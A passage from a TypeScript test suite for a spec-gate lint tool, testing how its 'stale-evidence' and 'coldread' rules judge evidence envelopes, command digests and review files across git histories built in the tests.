      const { repo } = await proposedRepo();
      writeSpec(
        repo,
        "bindings.yaml",
        BIND_BINDINGS.replace("login works", "something else"),
      );
      await commitSpec(repo, "hand edit");
      return lintGit(repo);
    },
  );
});

describe("stale-evidence", () => {
  const SELECTOR_TEMPLATE = ["npx", "vitest", "run", "{selector}"];
  const TYPECHECK_TEMPLATE = ["npm", "run", "typecheck"];
  const SELECTOR_DIGEST = expectedCommandsDigest(SELECTOR_TEMPLATE);
  const TYPECHECK_DIGEST = expectedCommandsDigest(TYPECHECK_TEMPLATE);
  const FOREIGN = "f".repeat(40);

  const envelope = (
    commit: string,
    digest: string,
    over: Record<string, unknown> = {},
  ) =>
    `${JSON.stringify({
      schema_version: 1,
      phase: "baseline",
      producer: "host",
      time: "2000-01-31T12:00:00Z",
      commit,
      dirty: false,
      commands_digest: digest,
      selector: null,
      command: SELECTOR_TEMPLATE,
      exit: 0,
      result: "pass",
      ...over,
    })}\n`;

  const cleanTp2 = (commit: string) =>
    envelope(commit, SELECTOR_DIGEST, { selector: "login works" });
  const cleanTp3 = (commit: string) => envelope(commit, TYPECHECK_DIGEST);

  async function evidenceHistory(): Promise<{ repo: Repo; c1: string }> {
    const repo = await Repo.create();
    await repo.commit({ "README.md": "one\n" }, "init");
    const c1 = await repo.commit(
      { ".spec-gate/commands.yaml": COMMANDS_WITH_SELECTOR },
      "commands",
    );
    await repo.setRef(REMOTE_MAIN, c1);
    await repo.checkout("pr", c1);
    return { repo, c1 };
  }

  function specWithEvidence(ref: string, files: Record<string, string>) {
    return {
      ...specFiles({ base: ref, ref, plan: EVIDENCE_PLAN }),
      [`${SPEC_REL}/bindings.yaml`]: EVIDENCE_BINDINGS,
      ...files,
    };
  }

  gitCase(
    "stale-evidence",
    "pass",
    "clean baseline envelopes; a closure envelope with a foreign commit, digest, selector and dirty flag is never stale",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]:
            cleanTp2(c1) +
            envelope(FOREIGN, "f".repeat(64), {
              phase: "closure",
              dirty: true,
              selector: "bogus",
              result: "fail",
            }),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      return lintIn(repo, DEFAULT);
    },
  );

  async function oneTp2Change(
    tp2Line: string,
  ): Promise<ReturnType<typeof lintIn>> {
    const { repo, c1 } = await evidenceHistory();
    await repo.commit(
      specWithEvidence(c1, {
        [`${SPEC_REL}/evidence/TP-2.jsonl`]: tp2Line,
        [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
      }),
      "spec and evidence",
    );
    return lintIn(repo, DEFAULT);
  }

  const staleAt = (code: string) =>
    expect.objectContaining({
      level: "warning",
      file: "evidence/TP-2.jsonl",
      path: "[0]",
      line: 1,
      id: "TP-2",
      code,
    });

  gitCase(
    "stale-evidence",
    "fail",
    "cause commit: the envelope commit is no longer the base_commit",
    async () => {
      const report = await oneTp2Change(
        envelope(FOREIGN, SELECTOR_DIGEST, { selector: "login works" }),
      );
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("commit-mismatch"),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "cause dirty: the envelope was gathered on a dirty work tree",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: envelope(c1, SELECTOR_DIGEST, {
            selector: "login works",
            dirty: true,
          }),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([staleAt("dirty")]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "the status gate is open (--final): the same finding is an error, not a warning",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: envelope(c1, SELECTOR_DIGEST, {
            selector: "login works",
            dirty: true,
          }),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT, { final: true });
      expect(ofRule(report, "stale-evidence")).toEqual([
        expect.objectContaining({ level: "error", code: "dirty", id: "TP-2" }),
      ]);
      expect(report.errors.map((f) => f.rule)).toContain("stale-evidence");
      expect(report.warnings.map((f) => f.rule)).not.toContain(
        "stale-evidence",
      );
      return report;
    },
  );

  // A row is stale only when none of its baseline envelopes is free of every
  // cause: one clean, matching line clears the others, in either order, and
  // the same file without the clean line fails (the cause tests above).
  // The base no-unused-vars rule reads the names in a signature as variables.
  // eslint-disable-next-line no-unused-vars
  type StaleLine = (commit: string) => string;
  const causes: readonly (readonly [string, StaleLine])[] = [
    [
      "dirty",
      (c1) =>
        envelope(c1, SELECTOR_DIGEST, { selector: "login works", dirty: true }),
    ],
    [
      "commit",
      () => envelope(FOREIGN, SELECTOR_DIGEST, { selector: "login works" }),
    ],
    [
      "selector",
      (c1) => envelope(c1, SELECTOR_DIGEST, { selector: "login broken" }),
    ],
    [
      "digest",
      (c1) => envelope(c1, TYPECHECK_DIGEST, { selector: "login works" }),
    ],
  ];
  for (const [cause, stale] of causes) {
    for (const order of ["stale first", "clean first"] as const) {
      gitCase(
        "stale-evidence",
        "pass",
        `a ${cause}-stale line and a later clean, matching line, ${order}: the row is not stale`,
        async () => {
          const { repo, c1 } = await evidenceHistory();
          const lines =
            order === "stale first"
              ? stale(c1) + cleanTp2(c1)
              : cleanTp2(c1) + stale(c1);
          await repo.commit(
            specWithEvidence(c1, {
              [`${SPEC_REL}/evidence/TP-2.jsonl`]: lines,
              [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
            }),
            "spec and evidence",
          );
          return lintIn(repo, DEFAULT);
        },
      );
    }
  }

  // The line that clears a stays-green row must also prove it green: a stale
  // passing line next to a clean failing or skipped one leaves the row stale,
  // in either order. A row of another kind keeps the rule of any clean line.
  const notGreen = (
    c1: string,
    over: Record<string, unknown>,
    selector: string | null,
  ) =>
    envelope(c1, selector === null ? TYPECHECK_DIGEST : SELECTOR_DIGEST, {
      selector,
      ...over,
    });
  const notProving: readonly (readonly [string, Record<string, unknown>])[] = [
    ["fail", { result: "fail", exit: 1 }],
    ["skip", { result: "skip", exit: null }],
    ["pass with a non-zero exit", { result: "pass", exit: 1 }],
  ];
  for (const [name, over] of notProving) {
    for (const order of ["stale first", "clean first"] as const) {
      gitCase(
        "stale-evidence",
        "fail",
        `stays-green: a stale-digest pass and a clean ${name} line, ${order}: the row stays stale`,
        async () => {
          const { repo, c1 } = await evidenceHistory();
          const stale = causes[3]![1](c1);
          const clean = notGreen(c1, over, "login works");
          await repo.commit(
            specWithEvidence(c1, {
              [`${SPEC_REL}/evidence/TP-2.jsonl`]:
                order === "stale first" ? stale + clean : clean + stale,
              [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
            }),
            "spec and evidence",
          );
          const report = lintIn(repo, DEFAULT, { final: true });
          expect(
            ofRule(report, "stale-evidence").map((f) => [f.id, f.code]),
          ).toEqual([["TP-2", "digest-mismatch"]]);
          return report;
        },
      );
    }
    gitCase(
      "stale-evidence",
      "pass",
      `another kind: a stale-digest pass and a clean ${name} line clear a static row`,
      async () => {
        const { repo, c1 } = await evidenceHistory();
        const stale = envelope(c1, SELECTOR_DIGEST);
        await repo.commit(
          specWithEvidence(c1, {
            [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
            [`${SPEC_REL}/evidence/TP-3.jsonl`]:
              stale + notGreen(c1, over, null),
          }),
          "spec and evidence",
        );
        return lintIn(repo, DEFAULT, { final: true });
      },
    );
  }

  gitCase(
    "stale-evidence",
    "pass",
    "a stays-green row with only a clean failing line: stale-evidence is silent, unproven reports",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: notGreen(
            c1,
            { result: "fail", exit: 1 },
            "login works",
          ),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT, { final: true });
      expect(ofRule(report, "stale-evidence")).toEqual([]);
      expect(ofRule(report, "unproven").map((f) => f.id)).toEqual(["TP-2"]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "two stale lines of one row and no clean one: every cause of every line is reported",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]:
            causes[0]![1](c1) + causes[1]![1](c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(
        ofRule(report, "stale-evidence").map((f) => [f.line, f.code]),
      ).toEqual([
        [1, "dirty"],
        [2, "commit-mismatch"],
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "a clean line of another row does not clear a stale row",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: causes[0]![1](c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence").map((f) => f.id)).toEqual([
        "TP-2",
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "cause digest: the digest of the command with the selector substituted in is not the digest of the command set at commands_ref",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: envelope(
            c1,
            expectedCommandsDigest(["npx", "vitest", "run", "login works"]),
            { selector: "login works" },
          ),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("digest-mismatch"),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "cause selector: the envelope selector is not the row's binding selector",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: envelope(c1, SELECTOR_DIGEST, {
            selector: "login broken",
          }),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("selector-mismatch"),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "cause command-unknown: the row is selector-bound and the set at commands_ref has no command with {selector}",
    async () => {
      const repo = await Repo.create();
      await repo.commit({ "README.md": "one\n" }, "init");
      const c1 = await repo.commit(
        { ".spec-gate/commands.yaml": COMMANDS_OK },
        "commands",
      );
      await repo.setRef(REMOTE_MAIN, c1);
      await repo.checkout("pr", c1);
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("command-unknown"),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "pass",
    "the selector-bound twin: the set at commands_ref carries the selector command, so the digest is judged",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      return lintIn(repo, DEFAULT);
    },
  );

  /** Writes the untracked probe command set `text` into the work tree of `repo`; its path. */
  function probeFile(repo: Repo, text: string): string {
    const file = path.join(repo.dir, "probe", "commands.yaml");
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, text);
    return file;
  }

  // Probe mode: the same clean envelopes, judged against the --probe-commands
  // set instead of the set at commands_ref, in both directions.
  gitCase(
    "stale-evidence",
    "pass",
    "probe mode: the set at commands_ref lacks the selector command, the probe set has it",
    async () => {
      const repo = await Repo.create();
      await repo.commit({ "README.md": "one\n" }, "init");
      const c1 = await repo.commit(
        { ".spec-gate/commands.yaml": COMMANDS_OK },
        "commands",
      );
      await repo.setRef(REMOTE_MAIN, c1);
      await repo.checkout("pr", c1);
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      return lintIn(repo, DEFAULT, {
        probeCommands: probeFile(repo, COMMANDS_WITH_SELECTOR),
      });
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "probe mode: the probe set's selector command differs from the one at commands_ref",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT, {
        probeCommands: probeFile(
          repo,
          COMMANDS_WITH_SELECTOR.replace('"run", "{selector}"', '"{selector}"'),
        ),
      });
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("digest-mismatch"),
      ]);
      return report;
    },
  );

  async function withBindings(
    bindings: string,
    // The base no-unused-vars rule reads the names in a signature as variables.
    // eslint-disable-next-line no-unused-vars
    tp2: (commit: string) => string,
  ): Promise<ReturnType<typeof lintIn>> {
    const { repo, c1 } = await evidenceHistory();
    await repo.commit(
      {
        ...specFiles({ base: c1, ref: c1, plan: EVIDENCE_PLAN }),
        [`${SPEC_REL}/bindings.yaml`]: bindings,
        [`${SPEC_REL}/evidence/TP-2.jsonl`]: tp2(c1),
        [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
      },
      "spec and evidence",
    );
    return lintIn(repo, DEFAULT);
  }

  const NO_SELECTOR_BINDINGS =
    "TP-1:\n  status: new\nTP-2:\n  status: existing\n";

  gitCase(
    "stale-evidence",
    "fail",
    "cause command-unknown: the row is not static and its binding has no selector",
    async () => {
      const report = await withBindings(NO_SELECTOR_BINDINGS, (commit) =>
        envelope(commit, SELECTOR_DIGEST),
      );
      expect(ofRule(report, "stale-evidence")).toEqual([
        staleAt("command-unknown"),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "cause command-unknown without static evidence: a non-static row without a selector is reported even when no command set is read",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        {
          ...specFiles({ base: c1, ref: c1, plan: EVIDENCE_PLAN }),
          [`${SPEC_REL}/bindings.yaml`]: NO_SELECTOR_BINDINGS,
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: envelope(c1, SELECTOR_DIGEST),
        },
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        expect.objectContaining({
          level: "warning",
          file: "evidence/TP-2.jsonl",
          id: "TP-2",
          code: "command-unknown",
          message: expect.stringContaining(
            "row is not static and its binding has no selector",
          ),
        }),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "pass",
    "the unbound-row twin: the same row with a selector in its binding has a determinable command",
    async () => withBindings(EVIDENCE_BINDINGS, cleanTp2),
  );

  gitCase(
    "stale-evidence",
    "fail",
    "evidence only of the static row: its command alone reads the set at commands_ref and a wrong digest is stale",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: envelope(c1, "0".repeat(64)),
        }),
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        expect.objectContaining({
          level: "warning",
          file: "evidence/TP-3.jsonl",
          path: "[0]",
          line: 1,
          id: "TP-3",
          code: "digest-mismatch",
        }),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "pass",
    "the static-only twin: the digest of the static row's one command at commands_ref is fresh",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        }),
        "spec and evidence",
      );
      return lintIn(repo, DEFAULT);
    },
  );

  // A `static` row expects a `null` envelope selector whatever its binding
  // carries, and its command stays its `check_command_ref` entry: the one
  // rule of `expectedSelector` and `rowTemplate` that `closure`
  // (test/closure/kinds.test.ts) and `plan-evidence`
  // (test/plan-evidence/cli.test.ts) judge the same row by.
  const STATIC_SELECTOR = "the type check";
  const staticBindings = (bound: boolean) =>
    EVIDENCE_BINDINGS +
    (bound
      ? `TP-3:\n  status: existing\n  selector: ${STATIC_SELECTOR}\n`
      : "TP-3:\n  status: existing\n");

  const staticRowCases: readonly {
    name: string;
    bound: boolean;
    selector: string | null;
    digest?: string;
    codes: readonly string[];
  }[] = [
    {
      name: "a binding with no selector and an envelope with a null selector: fresh",
      bound: false,
      selector: null,
      codes: [],
    },
    {
      name: "a binding with no selector and an envelope carrying one: selector-mismatch",
      bound: false,
      selector: STATIC_SELECTOR,
      codes: ["selector-mismatch"],
    },
    {
      name: "a binding carrying a selector and an envelope with a null selector: fresh, the binding selector is not expected",
      bound: true,
      selector: null,
      codes: [],
    },
    {
      name: "a binding carrying a selector and an envelope carrying that same selector: selector-mismatch, the row expects null",
      bound: true,
      selector: STATIC_SELECTOR,
      codes: ["selector-mismatch"],
    },
    {
      name: "a binding carrying a selector and the digest of the selector command: digest-mismatch, the row's command is its check_command_ref entry",
      bound: true,
      selector: null,
      digest: SELECTOR_DIGEST,
      codes: ["digest-mismatch"],
    },
  ];
  for (const c of staticRowCases) {
    gitCase(
      "stale-evidence",
      c.codes.length === 0 ? "pass" : "fail",
      `the static row with ${c.name}`,
      async () => {
        const { repo, c1 } = await evidenceHistory();
        await repo.commit(
          {
            ...specFiles({ base: c1, ref: c1, plan: EVIDENCE_PLAN }),
            [`${SPEC_REL}/bindings.yaml`]: staticBindings(c.bound),
            [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
            [`${SPEC_REL}/evidence/TP-3.jsonl`]: envelope(
              c1,
              c.digest ?? TYPECHECK_DIGEST,
              { selector: c.selector },
            ),
          },
          "spec and evidence",
        );
        const report = lintIn(repo, DEFAULT);
        expect(ofRule(report, "stale-evidence")).toEqual(
          c.codes.map((code) =>
            expect.objectContaining({
              level: "warning",
              file: "evidence/TP-3.jsonl",
              path: "[0]",
              line: 1,
              id: "TP-3",
              code,
            }),
          ),
        );
        for (const finding of ofRule(report, "stale-evidence")) {
          if (finding.code === "selector-mismatch") {
            expect(finding.message).toContain(
              "the selector its row expects is null",
            );
          }
        }
        return report;
      },
    );
  }

  gitCase(
    "stale-evidence",
    "pass",
    "a static row whose binding carries a selector and whose check_command_ref names no command of the set: no command-unknown from the selector, static-command-unknown reports it",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        {
          ...specFiles({
            base: c1,
            ref: c1,
            plan: EVIDENCE_PLAN.replace(
              "check_command_ref: typecheck",
              "check_command_ref: nope",
            ),
          }),
          [`${SPEC_REL}/bindings.yaml`]: staticBindings(true),
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: envelope(c1, TYPECHECK_DIGEST),
        },
        "spec and evidence",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([]);
      expect(ofRule(report, "static-command-unknown").map((f) => f.id)).toEqual(
        ["TP-3"],
      );
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "a commands_ref that failed the ancestry check: the digest is not judged and the rule says so once",
    async () => {
      const { repo } = await evidenceHistory();
      const fork = await repo.commit({ "fork.txt": "f\n" }, "fork commands");
      await repo.commit(
        {
          ...specWithEvidence(fork, {
            [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(fork),
            [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(fork),
          }),
        },
        "spec naming the fork",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "commands-ref-not-ancestor")).toHaveLength(1);
      expect(ofRule(report, "stale-evidence")).toEqual([
        expect.objectContaining({
          file: "repo:.spec-gate/commands.yaml",
          path: "$",
          id: "commands",
          code: "commands-ref-untrusted",
        }),
      ]);
      return report;
    },
  );

  gitCase(
    "stale-evidence",
    "fail",
    "no command set at commands_ref: the digest is not judged and the rule says so once",
    async () => {
      const { repo, c1 } = await evidenceHistory();
      // c1's parent holds no .spec-gate/commands.yaml; base_commit stays c1.
      const c0 = await repo.sh("rev-parse", `${c1}^`);
      await repo.commit(
        {
          ...specFiles({ base: c1, ref: c0, plan: EVIDENCE_PLAN }),
          [`${SPEC_REL}/bindings.yaml`]: EVIDENCE_BINDINGS,
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: cleanTp3(c1),
        },
        "spec naming the pre-commands commit",
      );
      const report = lintIn(repo, DEFAULT);
      expect(ofRule(report, "stale-evidence")).toEqual([
        expect.objectContaining({
          file: "repo:.spec-gate/commands.yaml",
          id: "commands",
          code: "commands-file-missing",
        }),
      ]);
      return report;
    },
  );

  describe("the command set is read at commands_ref, not at the moved default tip", () => {
    const NEW_TEMPLATE = ["npm", "run", "check"];
    const NEW_DIGEST = expectedCommandsDigest(NEW_TEMPLATE);
    const MOVED_COMMANDS = COMMANDS_WITH_SELECTOR.replace(
      'argv: ["npm", "run", "typecheck"]',
      `argv: ${JSON.stringify(NEW_TEMPLATE)}`,
    );

    async function movedTip(tp3Digest: string) {
      const { repo, c1 } = await evidenceHistory();
      await repo.commit(
        specWithEvidence(c1, {
          [`${SPEC_REL}/evidence/TP-2.jsonl`]: cleanTp2(c1),
          [`${SPEC_REL}/evidence/TP-3.jsonl`]: envelope(c1, tp3Digest),
        }),
        "spec and evidence",
      );
      // The default branch moves on and changes the typecheck command.
      await repo.checkout("main");
      const c2 = await repo.commit(
        { ".spec-gate/commands.yaml": MOVED_COMMANDS },
        "commands move on",
      );
      await repo.setRef(REMOTE_MAIN, c2);
      await repo.checkout("pr");
      return { repo, c1, c2 };
    }

    gitCase(
      "stale-evidence",
      "pass",
      "the digest of the command set at commands_ref stays fresh when the default tip changed the command",
      async () => {
        const { repo } = await movedTip(TYPECHECK_DIGEST);
        const report = lintIn(repo, DEFAULT);
        expect(ofRule(report, "base-commit-not-ancestor")).toEqual([]);
        return report;
      },
    );

    gitCase(
      "stale-evidence",
      "fail",
      "the digest of the command set at the default tip is stale against commands_ref",
      async () => {
        const { repo } = await movedTip(NEW_DIGEST);
        const report = lintIn(repo, DEFAULT);
        expect(ofRule(report, "stale-evidence")).toEqual([
          expect.objectContaining({
            file: "evidence/TP-3.jsonl",
            id: "TP-3",
            code: "digest-mismatch",
          }),
        ]);
        return report;
      },
    );
  });
});

describe("coldread", () => {
  const FINAL = { final: true };
  const TOO_LONG = "f".repeat(64);

  /** A cold read whose frontmatter adds the loop outcome `front` verbatim. */
  const outcomeText = (digest: string, front: string): string =>
    `---\ndigest: ${digest}\nindependent: true\n${front}---\n\nNo findings.\n`;

  /** A repository whose HEAD holds the spec of `plan`, with `extra` files on top. */
  async function specWith(
    options: {
      plan?: string;
      /** False: no cold read at all. */
      fresh?: boolean;
      independent?: boolean;
      // eslint-disable-next-line no-unused-vars
      ref?: (c0: string, c1: string) => string;
    } = {},
    extra: Record<string, string | null | { linkTo: string }> = {},
  ) {
    const { repo, c0, c1 } = await plainHistory();
    const ref = options.ref?.(c0, c1) ?? c1;
    const files = specFiles({
      base: c1,
      ref,
      plan: options.plan ?? STATIC_PLAN,
      ...(options.fresh === false
        ? {}
        : { repo, independent: options.independent ?? true }),
    });
    await repo.commit({ ...files, ...extra }, "spec");
    return { repo, c0, c1 };
  }

  const coldErrors = (r: LintReport) => ofRule(r, "coldread");

  gitCase(
    "coldread",
    "pass",
    "the cold read names the digest of the normative layer now",
    async () => {
      const { repo } = await specWith();
      return lintIn(repo, DEFAULT, FINAL);
    },
  );

  gitCase(
    "coldread",
    "fail",
    "no cold read at all: coldread-missing",
    async () => {
      const { repo } = await specWith({ fresh: false });
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(coldErrors(report)).toEqual([
        expect.objectContaining({
          level: "error",
          file: COLDREAD_FILE,
          code: "coldread-missing",
        }),
      ]);
      expect(report.ok).toBe(false);
      return report;
    },
  );

  it("the digest the lint compares with is the one spec-gate digest prints, command argv included", async () => {
    const { repo } = await specWith({ fresh: false });
    const printed = computeSpecDigest(repo.spec);
    fs.mkdirSync(path.join(repo.spec, "review"));
    fs.writeFileSync(
      path.join(repo.spec, COLDREAD_FILE),
      coldreadText(printed),
    );
    const report = lintIn(repo, DEFAULT, FINAL);
    expect(coldErrors(report)).toEqual([]);
    expect(report.ok).toBe(true);
  });

  it("a cold read of another version of the normative layer is stale, and the message names both digests", async () => {
    const { repo } = await specWith({ fresh: false });
    const other = computeSpecDigest(repo.spec);
    fs.mkdirSync(path.join(repo.spec, "review"));
    fs.writeFileSync(
      path.join(repo.spec, COLDREAD_FILE),
      coldreadText("sha256:" + "0".repeat(64)),
    );
    const report = lintIn(repo, DEFAULT, FINAL);
    expect(coldErrors(report)).toEqual([
      expect.objectContaining({
        code: "coldread-stale",
        path: "frontmatter.digest",
        message: expect.stringContaining("sha256:" + "0".repeat(64)),
      }),
    ]);
    expect(coldErrors(report)[0]!.message).toContain(other);
    expect(report.ok).toBe(false);
  });

  it("an edit of the normative layer after the cold read makes it stale, an edit of the status or of a binding does not", async () => {
    const { repo } = await specWith();
    expect(coldErrors(lintIn(repo, DEFAULT, FINAL))).toEqual([]);
    const specFile = path.join(repo.spec, "spec.md");
    const text = fs.readFileSync(specFile, "utf8");
    // status is not part of the digest
    fs.writeFileSync(
      specFile,
      text.replace("status: draft", "status: proposed"),
    );
    expect(coldErrors(lintIn(repo, DEFAULT, FINAL))).toEqual([]);
    // the goal is
    fs.writeFileSync(
      specFile,
      text.replace("Reject a token", "Refuse a token"),
    );
    expect(coldErrors(lintIn(repo, DEFAULT, FINAL)).map((f) => f.code)).toEqual(
      ["coldread-stale"],
    );
    fs.writeFileSync(specFile, text);
    // a test-plan row field that is normative
    const planFile = path.join(repo.spec, "testplan.yaml");
    const plan = fs.readFileSync(planFile, "utf8");
    fs.writeFileSync(
      planFile,
      plan.replace("the type check passes", "the types check out"),
    );
    expect(coldErrors(lintIn(repo, DEFAULT, FINAL)).map((f) => f.code)).toEqual(
      ["coldread-stale"],
    );
  });

  it("a cold read copied from a spec with another id is stale", async () => {
    const a = await specWith();
    const copied = fs.readFileSync(
      path.join(a.repo.spec, COLDREAD_FILE),
      "utf8",
    );
    const b = await specWith({ fresh: false }, { [COLDREAD_REL]: copied });
    expect(coldErrors(lintIn(b.repo, DEFAULT, FINAL))).toEqual([]);
    const specFile = path.join(b.repo.spec, "spec.md");
    fs.writeFileSync(
      specFile,
      fs
        .readFileSync(specFile, "utf8")
        .replace("id: tiny-valid", "id: other-spec"),
    );
    expect(
      coldErrors(lintIn(b.repo, DEFAULT, FINAL)).map((f) => f.code),
    ).toEqual(["coldread-stale"]);
  });

  describe("a digest that cannot be computed is an error, never a pass", () => {
    const codes = (r: LintReport) => coldErrors(r).map((f) => f.code);
    const given = { [COLDREAD_REL]: coldreadText("sha256:" + "0".repeat(64)) };

    it("a row names a command the set lacks", async () => {
      const plan = STATIC_PLAN.replace(
        "check_command_ref: typecheck",
        "check_command_ref: nope",
      );
      const { repo } = await specWith({ plan, fresh: false }, given);
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(codes(report)).toEqual(["coldread-digest-failed"]);
      expect(coldErrors(report)[0]!.message).toContain("command-ref-unknown");
      expect(report.ok).toBe(false);
    });

    it("commands_ref holds no command set", async () => {
      const { repo } = await specWith({ fresh: false, ref: (c0) => c0 }, given);
      expect(codes(lintIn(repo, DEFAULT, FINAL))).toEqual([
        "coldread-digest-failed",
      ]);
    });

    it("commands_ref is not a commit of the repository", async () => {
      const { repo } = await specWith(
        { fresh: false, ref: () => "a".repeat(40) },
        given,
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(codes(report)).toEqual(["coldread-digest-failed"]);
      expect(coldErrors(report)[0]!.message).toContain("not-a-commit");
    });

    it("commands_ref is not an ancestor of the default branch, so its command set is not read", async () => {
      const { repo, c1 } = await plainHistory();
      await repo.checkout("side", c1);
      const side = await repo.commit(
        { ".spec-gate/commands.yaml": COMMANDS_WITH_LINT },
        "side",
      );
      await repo.checkout("pr");
      await repo.commit(
        {
          ...specFiles({ base: c1, ref: side, plan: STATIC_PLAN }),
          ...given,
        },
        "spec",
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(codes(report)).toEqual(["coldread-digest-failed"]);
      expect(coldErrors(report)[0]!.message).toContain(
        "commands-ref-untrusted",
      );
